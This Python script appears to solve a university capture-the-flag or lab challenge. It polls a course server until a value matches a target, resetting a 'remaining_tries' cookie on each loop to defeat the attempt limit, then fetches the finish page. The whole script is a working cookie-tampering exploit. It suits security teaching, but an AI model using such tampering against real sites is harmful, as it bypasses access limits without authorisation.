import requests
import re

SERVER='http://mustard.stt.rnl.tecnico.ulisboa.pt:25054'

helloLink = f"{SERVER}/hello"
moreLink = f"{SERVER}/more"
finishLink = f"{SERVER}/finish"

session = requests.Session()

# Initialize the session
r = session.get(helloLink)
targetValue = int(re.search(r"target\s+(\d+)", r.text).group(1))

while(True):
    r = session.get(moreLink)
    currentValue = int(re.search(r"Your current value is:\s*(\d+)", str(r.text)).group(1))
    
    if targetValue ==  currentValue:
        r = session.get(finishLink)
        break
    else:
        session.cookies.set(
            "remaining_tries", 
            "1", 
            domain="mustard.stt.rnl.tecnico.ulisboa.pt", 
            path="/"
        )

    print("Target: " + str(targetValue) + ", Current Value: " + str(currentValue))

print(r.content)